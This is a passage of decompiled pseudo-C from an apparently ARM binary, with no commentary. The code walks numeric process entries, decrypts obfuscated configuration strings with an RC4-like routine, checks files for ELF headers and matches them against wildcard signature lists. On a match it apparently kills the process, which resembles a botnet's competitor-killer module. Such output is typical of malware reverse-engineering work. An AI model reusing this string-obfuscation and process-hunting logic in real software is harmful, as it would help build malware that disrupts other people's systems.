          iVar6 = FUN_0006a3cc(auStack_383c);
          uVar21 = local_183c;
          if (iVar6 != 0) {
            uVar4 = FUN_0006a0a8(iVar6 + 1);
            if (uVar4 <= uVar21) {
              uVar16 = 0;
              puVar13 = local_1838;
              puVar17 = auStack_383c;
              do {
                uVar19 = 0;
                if (uVar4 != 0) {
                  while( true ) {
                    puVar15 = (undefined1 *)(uint)*(byte *)(iVar6 + 1 + uVar19);
                    if (puVar15 != (undefined1 *)0x3f) {
                      puVar17 = (undefined1 *)(uint)(byte)puVar13[uVar19];
                    }
                    if (puVar15 != (undefined1 *)0x3f && puVar17 != puVar15) break;
                    uVar19 = uVar19 + 1;
                    if (uVar4 == uVar19) goto LAB_00049008;
                  }
                }
                if (uVar19 == uVar4) {
LAB_00049008:
                  if (uVar16 + uVar4 != -1) goto joined_r0x00048fa8;
                  break;
                }
                uVar16 = uVar16 + 1;
                puVar13 = puVar13 + 1;
              } while (uVar16 <= uVar21 - uVar4);
            }
            local_3844 = local_3844 + 1;
          }
joined_r0x00048fa8:
          if (local_3844 < 3) {
            piVar5 = (int *)thunk_FUN_00062e90(8);
            if (piVar5 != (int *)0x0) {
              *piVar5 = iVar10;
              piVar5[1] = (int)DAT_00092250;
              DAT_00092250 = piVar5;
            }
          }
          else {
            FUN_00068b80(pbVar20);
            FUN_000653a0();
          }
        }
      }
      goto LAB_000482dc;
    }
    FUN_00061748(iVar14);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0004909c @ 0004909c
// ---------------------------------------------------------

/* WARNING: Restarted to delay deadcode elimination for space: stack */

bool FUN_0004909c(undefined4 param_1,undefined4 *param_2)

{
  short sVar1;
  char cVar2;
  char cVar3;
  uint uVar4;
  undefined4 uVar5;
  int iVar6;
  ushort *puVar7;
  int *piVar8;
  undefined4 *puVar9;
  int iVar10;
  ushort *puVar11;
  int extraout_r1;
  byte bVar12;
  uint extraout_r2;
  int *piVar13;
  char cVar14;
  undefined1 *puVar15;
  uint uVar16;
  int iVar17;
  uint uVar18;
  uint uVar19;
  int iVar20;
  int *piVar21;
  uint uVar22;
  uint uVar23;
  byte *pbVar24;
  uint uVar25;
  bool bVar26;
  undefined8 in_d16;
  undefined8 uVar27;
  undefined8 in_d18;
  undefined1 local_2128 [512];
  int local_1f28 [1792];
  undefined1 auStack_328 [512];
  undefined4 local_128 [4];
  ushort auStack_118 [6];
  undefined4 uStack_10c;
  undefined4 local_108 [3];
  ushort auStack_fc [6];
  ushort local_f0 [102];
  
  FUN_00047e20();
  FUN_00069918(local_1f28,0,0x200);
  FUN_00069918(auStack_328,0,0x200);
  iVar6 = DAT_0009224c;
  if (*(char *)(DAT_0009224c + 0x86) != '\0') {
    FUN_0003b4d0(local_2128);
    uVar25 = (uint)*(ushort *)(iVar6 + 0x84);
    pbVar24 = *(byte **)(iVar6 + 0x80);
    FUN_00037950(local_128,local_2128,0x100);
    if (uVar25 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar4 = 1;
      do {
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar17 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar17);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        uVar18 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar18 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar25 = uVar25 - 1;
        uVar4 = *(byte *)((int)local_128 +
                         ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                          (uint)*(byte *)((int)local_128 + iVar17) & 0xff)) ^ uVar18;
        uVar22 = uVar4 & 0xff;
        *pbVar24 = *pbVar24 ^ (byte)(uVar22 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar22 >> 5));
        pbVar24 = pbVar24 + 1;
        uVar4 = uVar18;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar6 + 0x86) = 0;
  }
  uVar5 = FUN_00069df4(local_1f28,*(undefined4 *)(iVar6 + 0x80));
  FUN_00069a20(uVar5,param_1);
  if (*(char *)(iVar6 + 0xce) != '\0') {
    FUN_0003b4d0(local_2128);
    uVar25 = (uint)*(ushort *)(iVar6 + 0xcc);
    pbVar24 = *(byte **)(iVar6 + 200);
    FUN_00037950(local_128,local_2128,0x100);
    if (uVar25 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar4 = 1;
      do {
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar17 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar17);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        uVar18 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar18 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar4 = uVar18;
        uVar25 = uVar25 - 1;
        uVar18 = *(byte *)((int)local_128 +
                          ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                           (uint)*(byte *)((int)local_128 + iVar17) & 0xff)) ^ uVar4;
        uVar22 = uVar18 & 0xff;
        *pbVar24 = *pbVar24 ^ (byte)(uVar22 >> 4) ^ ((byte)(uVar18 << 3) | (byte)(uVar22 >> 5));
        pbVar24 = pbVar24 + 1;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar6 + 0xce) = 0;
  }
  FUN_00069a20(local_1f28,*(undefined4 *)(iVar6 + 200));
  iVar6 = FUN_0006a0a8();
  *(undefined1 *)((int)local_1f28 + iVar6) = 0;
  iVar6 = FUN_00061e70(local_1f28,0);
  if (iVar6 < 0) {
    return false;
  }
  iVar10 = FUN_0006b950(iVar6,auStack_328,0x1ff);
  FUN_0006b6d4(iVar6);
  iVar6 = DAT_0009224c;
  if (iVar10 < 1) {
    return false;
  }
  auStack_328[iVar10] = 0;
  if (*(char *)(DAT_0009224c + 0xfe) != '\0') {
    FUN_0003b4d0(local_2128);
    uVar25 = (uint)*(ushort *)(iVar6 + 0xfc);
    pbVar24 = *(byte **)(iVar6 + 0xf8);
    FUN_00037950(local_128,local_2128,0x100);
    if (uVar25 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar4 = 1;
      do {
        uVar18 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar17 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar17);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        if (-1 < (int)uVar4) {
          uVar18 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar25 = uVar25 - 1;
        uVar4 = *(byte *)((int)local_128 +
                         ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                          (uint)*(byte *)((int)local_128 + iVar17) & 0xff)) ^ uVar18;
        uVar22 = uVar4 & 0xff;
        *pbVar24 = *pbVar24 ^ (byte)(uVar22 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar22 >> 5));
        uVar4 = uVar18;
        pbVar24 = pbVar24 + 1;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar6 + 0xfe) = 0;
  }
  iVar10 = FUN_0006a570(auStack_328,*(undefined4 *)(iVar6 + 0xf8));
  if (iVar10 == 0) {
    return false;
  }
  iVar17 = FUN_0006a4ac(iVar10 + 5,&DAT_0001556a);
  uVar5 = FUN_00068b80(iVar10 + 5 + iVar17);
  *param_2 = uVar5;
  FUN_00069918(auStack_328,0,0x200);
  FUN_00069918(local_2128,0,0x200);
  if (*(char *)(iVar6 + 0x86) != '\0') {
    FUN_0003b4d0(local_1f28);
    uVar25 = (uint)*(ushort *)(iVar6 + 0x84);
    pbVar24 = *(byte **)(iVar6 + 0x80);
    FUN_00037950(local_128,local_1f28,0x100);
    if (uVar25 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar4 = 1;
      do {
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar17 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar17);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        uVar18 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar18 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar4 = uVar18;
        uVar25 = uVar25 - 1;
        uVar18 = *(byte *)((int)local_128 +
                          ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                           (uint)*(byte *)((int)local_128 + iVar17) & 0xff)) ^ uVar4;
        uVar22 = uVar18 & 0xff;
        *pbVar24 = *pbVar24 ^ (byte)(uVar22 >> 4) ^ ((byte)(uVar18 << 3) | (byte)(uVar22 >> 5));
        pbVar24 = pbVar24 + 1;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar6 + 0x86) = 0;
  }
  uVar5 = FUN_00069df4(auStack_328,*(undefined4 *)(iVar6 + 0x80));
  FUN_00069a20(uVar5,param_1);
  if (*(char *)(iVar6 + 0xe6) != '\0') {
    FUN_0003b4d0(local_1f28);
    uVar25 = (uint)*(ushort *)(iVar6 + 0xe4);
    pbVar24 = *(byte **)(iVar6 + 0xe0);
    FUN_00037950(local_128,local_1f28,0x100);
    if (uVar25 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar4 = 1;
      do {
        uVar18 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar17 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar17);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        if (-1 < (int)uVar4) {
          uVar18 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar25 = uVar25 - 1;
        uVar4 = *(byte *)((int)local_128 +
                         ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                          (uint)*(byte *)((int)local_128 + iVar17) & 0xff)) ^ uVar18;
        uVar22 = uVar4 & 0xff;
        *pbVar24 = *pbVar24 ^ (byte)(uVar22 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar22 >> 5));
        uVar4 = uVar18;
        pbVar24 = pbVar24 + 1;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar6 + 0xe6) = 0;
  }
  FUN_00069a20(auStack_328,*(undefined4 *)(iVar6 + 0xe0));
  iVar6 = FUN_0006a0a8();
  auStack_328[iVar6] = 0;
  uVar25 = FUN_0006b984(auStack_328,local_2128,0x1ff);
  if ((int)uVar25 < 1) {
    return 0 < (int)uVar25;
  }
  uVar4 = 0x1ff;
  if ((int)uVar25 < 0x1ff) {
    uVar4 = uVar25;
  }
  local_2128[uVar4] = 0;
  FUN_0006a1c8(param_2 + 3,local_2128,0xfff);
  *(undefined1 *)((int)param_2 + 0x100b) = 0;
  iVar6 = DAT_0009224c;
  if (*(char *)(DAT_0009224c + 0xf6) != '\0') {
    FUN_0003b4d0(local_1f28);
    uVar18 = (uint)*(ushort *)(iVar6 + 0xf4);
    pbVar24 = *(byte **)(iVar6 + 0xf0);
    FUN_00037950(local_128,local_1f28,0x100);
    if (uVar18 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar22 = 1;
      do {
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar17 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar17);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        uVar19 = (uVar22 >> 0x1f | uVar22 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar22) {
          uVar19 = uVar22 >> 0x1f | uVar22 << 1;
        }
        uVar18 = uVar18 - 1;
        uVar22 = *(byte *)((int)local_128 +
                          ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                           (uint)*(byte *)((int)local_128 + iVar17) & 0xff)) ^ uVar19;
        uVar23 = uVar22 & 0xff;
        *pbVar24 = *pbVar24 ^ (byte)(uVar23 >> 4) ^ ((byte)(uVar22 << 3) | (byte)(uVar23 >> 5));
        pbVar24 = pbVar24 + 1;
        uVar22 = uVar19;
      } while (uVar18 != 0);
    }
    *(undefined1 *)(iVar6 + 0xf6) = 0;
  }
  iVar6 = FUN_0006a570(param_2 + 3,*(undefined4 *)(iVar6 + 0xf0));
  if (iVar6 != 0) {
    param_2[2] = param_2[2] | 2;
  }
  iVar6 = FUN_00061e70(local_2128,0);
  if (-1 < iVar6) {
    iVar10 = FUN_0006b950(iVar6,local_128,0x40);
    if (0x33 < iVar10) {
                    /* WARNING: Ignoring partial resolution of indirect */
      uVar18 = 0x464c457f;
      VectorCopyLong(in_d16,1,1);
      uVar27 = VectorUnzip(in_d18,1);
      puVar7 = (ushort *)uVar27;
      bVar26 = puVar7 == (ushort *)0x464c457f;
      if (bVar26) {
        puVar7 = auStack_118;
        uVar18 = (uint)auStack_118[0];
      }
      if (bVar26 && uVar18 == 2) {
        cVar14 = (char)puVar7[-6];
        puVar11 = auStack_fc;
        iVar10 = 0x20;
        if (cVar14 == '\x02') {
          puVar11 = local_f0;
          iVar10 = 0x38;
        }
        uVar18 = (uint)*puVar11;
        if (0x80 < uVar18) {
LAB_00049c18:
          FUN_0006b6d4(iVar6);
LAB_00049c20:
          param_2[2] = param_2[2] | 1;
          goto LAB_00049974;
        }
        uVar5 = *(undefined4 *)(puVar7 + 10);
        puVar9 = &uStack_10c;
        if (cVar14 == '\x02') {
          puVar9 = local_108;
        }
        if (cVar14 != '\x02') {
          uVar5 = 0;
        }
        FUN_0006b8cc(iVar6,puVar11,*puVar9,uVar5);
        if (-1 < extraout_r1) {
          piVar8 = local_1f28;
          iVar10 = FUN_0006b950(iVar6,piVar8,iVar10 * uVar18);
          if (0 < iVar10) {
            if (uVar18 == 0) goto LAB_00049c18;
            uVar22 = 1;
            piVar21 = piVar8;
            do {
              piVar13 = piVar8;
              if (cVar14 == '\x02') {
                piVar13 = piVar21;
              }
              iVar10 = *piVar13;
              if (uVar18 <= uVar22) break;
              piVar21 = piVar21 + 0xe;
              piVar8 = piVar8 + 8;
              uVar22 = uVar22 + 1;
            } while (iVar10 != 3);
            FUN_0006b6d4(iVar6);
            if (iVar10 == 3) goto LAB_00049974;
            goto LAB_00049c20;
          }
        }
      }
    }
    FUN_0006b6d4(iVar6);
  }
LAB_00049974:
  iVar6 = DAT_0009224c;
  if (*(char *)(DAT_0009224c + 0x106) != '\0') {
    FUN_0003b4d0(local_1f28);
    pbVar24 = *(byte **)(iVar6 + 0x100);
    uVar18 = (uint)*(ushort *)(iVar6 + 0x104);
    FUN_00037950(local_128,local_1f28,0x100);
    if (uVar18 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar22 = 1;
      do {
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar17 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar17);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        uVar19 = (uVar22 >> 0x1f | uVar22 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar22) {
          uVar19 = uVar22 >> 0x1f | uVar22 << 1;
        }
        uVar18 = uVar18 - 1;
        uVar22 = *(byte *)((int)local_128 +
                          ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                           (uint)*(byte *)((int)local_128 + iVar17) & 0xff)) ^ uVar19;
        uVar23 = uVar22 & 0xff;
        *pbVar24 = *pbVar24 ^ (byte)(uVar23 >> 4) ^ ((byte)(uVar22 << 3) | (byte)(uVar23 >> 5));
        uVar22 = uVar19;
        pbVar24 = pbVar24 + 1;
      } while (uVar18 != 0);
    }
    *(undefined1 *)(iVar6 + 0x106) = 0;
  }
  piVar8 = (int *)FUN_00058624(*(undefined4 *)(iVar6 + 0x100),&DAT_0001527e);
  if (piVar8 == (int *)0x0) goto LAB_00049bac;
  iVar6 = *piVar8;
  iVar10 = piVar8[1];
  if (iVar10 < 1) {
LAB_00049b94:
    if (iVar6 != 0) goto LAB_00049b9c;
  }
  else {
    iVar17 = 0;
    do {
      iVar20 = *(int *)(iVar6 + iVar17 * 4);
      uVar18 = FUN_0006a0a8(iVar20);
      if (uVar18 <= uVar4) {
        puVar15 = local_2128;
        uVar19 = 0;
        uVar22 = extraout_r2;
        do {
          uVar23 = 0;
          if (uVar18 != 0) {
            while( true ) {
              uVar16 = (uint)*(byte *)(iVar20 + uVar23);
              if (uVar16 != 0x3f) {
                uVar22 = (uint)(byte)puVar15[uVar23];
              }
              if (uVar16 != 0x3f && uVar22 != uVar16) break;
              uVar23 = uVar23 + 1;
              if (uVar18 == uVar23) goto LAB_00049ac8;
            }
          }
          if (uVar23 == uVar18) {
LAB_00049ac8:
            if (0 < (int)(uVar19 + uVar18)) {
              param_2[2] = param_2[2] | 4;
            }
            break;
          }
          uVar19 = uVar19 + 1;
          puVar15 = puVar15 + 1;
        } while (uVar19 <= uVar4 - uVar18);
      }
      iVar17 = iVar17 + 1;
    } while (iVar17 != iVar10);
    if (iVar10 < 1) goto LAB_00049b94;
    iVar17 = 0;
    do {
      if (*(int *)(iVar6 + iVar17 * 4) != 0) {
        thunk_FUN_000623e0();
        *(undefined4 *)(iVar6 + iVar17 * 4) = 0;
      }
      iVar17 = iVar17 + 1;
    } while (iVar17 < iVar10);
LAB_00049b9c:
    thunk_FUN_000623e0(iVar6);
  }
  thunk_FUN_000623e0(piVar8);
LAB_00049bac:
  iVar6 = FUN_0006a3cc(local_2128);
  if (iVar6 != 0) {
    *(undefined1 *)(iVar6 + 1) = 0;
    FUN_000665b4(param_2 + 0x403,0x1000,"%s",local_2128);
  }
  return 0 < (int)uVar25;
}

// ---------------------------------------------------------
// Function: FUN_00049dbc @ 00049dbc
// ---------------------------------------------------------

void FUN_00049dbc(void)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  int *piVar5;
  int iVar6;
  int iVar7;
  uint *puVar8;
  byte bVar9;
  int iVar10;
  uint uVar11;
  char cVar12;
  uint uVar13;
  undefined1 *puVar14;
  int iVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  uint uVar19;
  uint uVar20;
  byte *pbVar21;
  uint uVar22;
  undefined8 uVar23;
  undefined1 auStack_3248 [8204];
  uint local_123c;
  undefined1 local_1238 [4096];
  byte abStack_238 [272];
  byte abStack_128 [260];
  
  iVar15 = (int)DAT_00092254;
  if (DAT_00092254 != (int *)0x0) {
    do {
      iVar15 = *(int *)(iVar15 + 4);
      thunk_FUN_000623e0();
    } while (iVar15 != 0);
  }
  DAT_00092254 = (int *)0x0;
  uVar23 = FUN_0006b670();
  uVar17 = DAT_0009224c;
  DAT_000922b4 = (undefined4)((ulonglong)uVar23 >> 0x20);
  DAT_000922b0 = (undefined4)uVar23;
  if (*(char *)(DAT_0009224c + 0x86) != '\0') {
    FUN_0003b4d0(auStack_3248);
    uVar22 = (uint)*(ushort *)(uVar17 + 0x84);
    pbVar21 = *(byte **)(uVar17 + 0x80);
    FUN_00037950(abStack_238,auStack_3248,0x100);
    if (uVar22 != 0) {
      iVar15 = 0;
      bVar9 = 0;
      cVar12 = '\0';
      uVar4 = 1;
      do {
        uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        iVar15 = (iVar15 + 1) % 0x100;
        bVar2 = abStack_238[iVar15];
        bVar9 = bVar2 + bVar9;
        sVar1 = (short)iVar15 + (ushort)bVar9;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_238[sVar1];
        abStack_238[iVar15] = abStack_238[bVar9];
        cVar12 = bVar3 + cVar12;
        abStack_238[bVar9] = bVar2;
        if (-1 < (int)uVar4) {
          uVar16 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar22 = uVar22 - 1;
        uVar4 = abStack_238
                [(uint)abStack_238[(byte)(cVar12 + bVar9)] + (uint)abStack_238[sVar1] & 0xff] ^
                uVar16;
        uVar18 = uVar4 & 0xff;
        *pbVar21 = *pbVar21 ^ (byte)(uVar18 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar18 >> 5));
        uVar4 = uVar16;
        pbVar21 = pbVar21 + 1;
      } while (uVar22 != 0);
    }
    *(undefined1 *)(uVar17 + 0x86) = 0;
    uVar23 = CONCAT44(DAT_000922b4,DAT_000922b0);
  }
  DAT_000922b4 = (undefined4)((ulonglong)uVar23 >> 0x20);
  DAT_000922b0 = (undefined4)uVar23;
  iVar15 = FUN_0006179c(*(undefined4 *)(uVar17 + 0x80));
  if (iVar15 == 0) {
    return;
  }
LAB_00049f8c:
  do {
    do {
      iVar6 = FUN_000617ec(iVar15);
      if (iVar6 == 0) {
        FUN_00061748(iVar15);
        return;
      }
      pbVar21 = (byte *)(iVar6 + 0x13);
    } while (9 < *pbVar21 - 0x30);
    iVar6 = FUN_00068b80(pbVar21);
    iVar7 = FUN_0006b8ac();
  } while ((iVar6 == iVar7) || (iVar7 = FUN_0006b8bc(), piVar5 = DAT_00092254, iVar6 == iVar7));
  for (; piVar5 != (int *)0x0; piVar5 = (int *)piVar5[1]) {
    if (*piVar5 == iVar6) goto LAB_00049f8c;
  }
  FUN_00069918(auStack_3248,0,0x3010);
  FUN_00047e20(pbVar21,auStack_3248);
  uVar4 = local_123c;
  uVar22 = DAT_0009224c;
  if (0 < (int)local_123c) {
    if (*(char *)(DAT_0009224c + 0x10e) != '\0') {
      FUN_0003b4d0(abStack_238);
      pbVar21 = *(byte **)(uVar22 + 0x108);
      uVar16 = (uint)*(ushort *)(uVar22 + 0x10c);
      FUN_00037950(abStack_128,abStack_238,0x100);
      if (uVar16 != 0) {
        iVar7 = 0;
        bVar9 = 0;
        cVar12 = '\0';
        uVar18 = 1;
        do {
          uVar13 = (uVar18 >> 0x1f | uVar18 << 1) ^ 0xd800a4;
          iVar7 = (iVar7 + 1) % 0x100;
          bVar2 = abStack_128[iVar7];
          bVar9 = bVar2 + bVar9;
          sVar1 = (short)iVar7 + (ushort)bVar9;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar3 = abStack_128[sVar1];
          abStack_128[iVar7] = abStack_128[bVar9];
          cVar12 = bVar3 + cVar12;
          abStack_128[bVar9] = bVar2;
          if (-1 < (int)uVar18) {
            uVar13 = uVar18 >> 0x1f | uVar18 << 1;
          }
          uVar16 = uVar16 - 1;
          uVar19 = abStack_128
                   [(uint)abStack_128[(byte)(cVar12 + bVar9)] + (uint)abStack_128[sVar1] & 0xff] ^
                   uVar13;
          uVar18 = uVar19 & 0xff;
          uVar17 = (uint)*pbVar21 ^ uVar18 >> 4;
          *pbVar21 = (byte)uVar17 ^ ((byte)(uVar19 << 3) | (byte)(uVar18 >> 5));
          pbVar21 = pbVar21 + 1;
          uVar18 = uVar13;
        } while (uVar16 != 0);
      }
      *(undefined1 *)(uVar22 + 0x10e) = 0;
    }
    puVar8 = (uint *)FUN_00058624(*(undefined4 *)(uVar22 + 0x108),&DAT_0001527e);
    uVar22 = DAT_0009224c;
    if (*(char *)(DAT_0009224c + 0x10e) == '\0') {
      FUN_0003b4d0(abStack_238);
      pbVar21 = *(byte **)(uVar22 + 0x108);
      uVar16 = (uint)*(ushort *)(uVar22 + 0x10c);
      FUN_00037950(abStack_128,abStack_238,0x100);
      if (uVar16 != 0) {
        iVar7 = 0;
        uVar13 = 0;
        iVar10 = 0;
        uVar18 = 1;
        do {
          uVar19 = (uVar18 >> 0x1f | uVar18 << 1) ^ 0xd800a4;
          iVar7 = (iVar7 + 1) % 0x100;
          bVar9 = abStack_128[iVar7];
          uVar13 = bVar9 + uVar13;
          sVar1 = (short)iVar7 + ((ushort)uVar13 & 0xff);
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_128[sVar1];
          abStack_128[iVar7] = abStack_128[uVar13 & 0xff];
          iVar10 = (uint)bVar2 + iVar10;
          abStack_128[uVar13 & 0xff] = bVar9;
          if (-1 < (int)uVar18) {
            uVar19 = uVar18 >> 0x1f | uVar18 << 1;
          }
          uVar16 = uVar16 - 1;
          uVar20 = abStack_128
                   [(uint)abStack_128[iVar10 + uVar13 & 0xff] + (uint)abStack_128[sVar1] & 0xff] ^
                   uVar19;
          uVar18 = uVar20 & 0xff;
          uVar17 = (uint)*pbVar21 ^ uVar18 >> 4;
          *pbVar21 = (byte)uVar17 ^ ((byte)(uVar20 << 3) | (byte)(uVar18 >> 5));
          pbVar21 = pbVar21 + 1;
          uVar18 = uVar19;
        } while (uVar16 != 0);
      }
      *(undefined1 *)(uVar22 + 0x10e) = 1;
    }
    if (puVar8 == (uint *)0x0) goto LAB_00049f70;
    uVar22 = puVar8[1];
    if (0 < (int)uVar22) goto code_r0x0004a2a0;
    goto LAB_00049f5c;
  }
  goto LAB_00049f70;
code_r0x0004a2a0:
  uVar18 = 0;
  uVar16 = *puVar8;
  while( true ) {
    iVar7 = *(int *)(uVar16 + uVar18 * 4);
    uVar13 = FUN_0006a0a8(iVar7);
    if (uVar13 <= uVar4) break;
LAB_0004a2bc:
    uVar18 = uVar18 + 1;
    if (uVar18 == uVar22) goto LAB_0004a33c;
  }
  uVar19 = 0;
  puVar14 = local_1238;
  while( true ) {
    uVar20 = 0;
    if (uVar13 != 0) {
      while( true ) {
        uVar11 = (uint)*(byte *)(iVar7 + uVar20);
        if (uVar11 != 0x3f) {
          uVar17 = (uint)(byte)puVar14[uVar20];
        }
        if (uVar11 != 0x3f && uVar17 != uVar11) break;
        uVar20 = uVar20 + 1;
        if (uVar13 == uVar20) goto LAB_0004a2b0;
      }
    }
    if (uVar20 == uVar13) break;
    uVar19 = uVar19 + 1;
    puVar14 = puVar14 + 1;
    if (uVar4 - uVar13 < uVar19) goto LAB_0004a2bc;
  }
LAB_0004a2b0:
  if ((int)(uVar19 + uVar13) < 1) goto LAB_0004a2bc;
  iVar7 = 0;
  do {
    if (*(int *)(*puVar8 + iVar7 * 4) != 0) {
      thunk_FUN_000623e0();
      uVar17 = *puVar8;
      uVar22 = puVar8[1];
      *(undefined4 *)(uVar17 + iVar7 * 4) = 0;
    }
    iVar7 = iVar7 + 1;
  } while (iVar7 < (int)uVar22);
  if (*puVar8 != 0) {
    thunk_FUN_000623e0();
  }
  thunk_FUN_000623e0(puVar8);
  FUN_000653a0(iVar6);
  goto LAB_00049f8c;
LAB_0004a33c:
  if (0 < (int)uVar22) {
    iVar7 = 0;
    do {
      if (*(int *)(*puVar8 + iVar7 * 4) != 0) {
        thunk_FUN_000623e0();
        uVar17 = *puVar8;
        uVar22 = puVar8[1];
        *(undefined4 *)(uVar17 + iVar7 * 4) = 0;
      }
      iVar7 = iVar7 + 1;
    } while (iVar7 < (int)uVar22);
  }
LAB_00049f5c:
  if (*puVar8 != 0) {
    thunk_FUN_000623e0();
  }
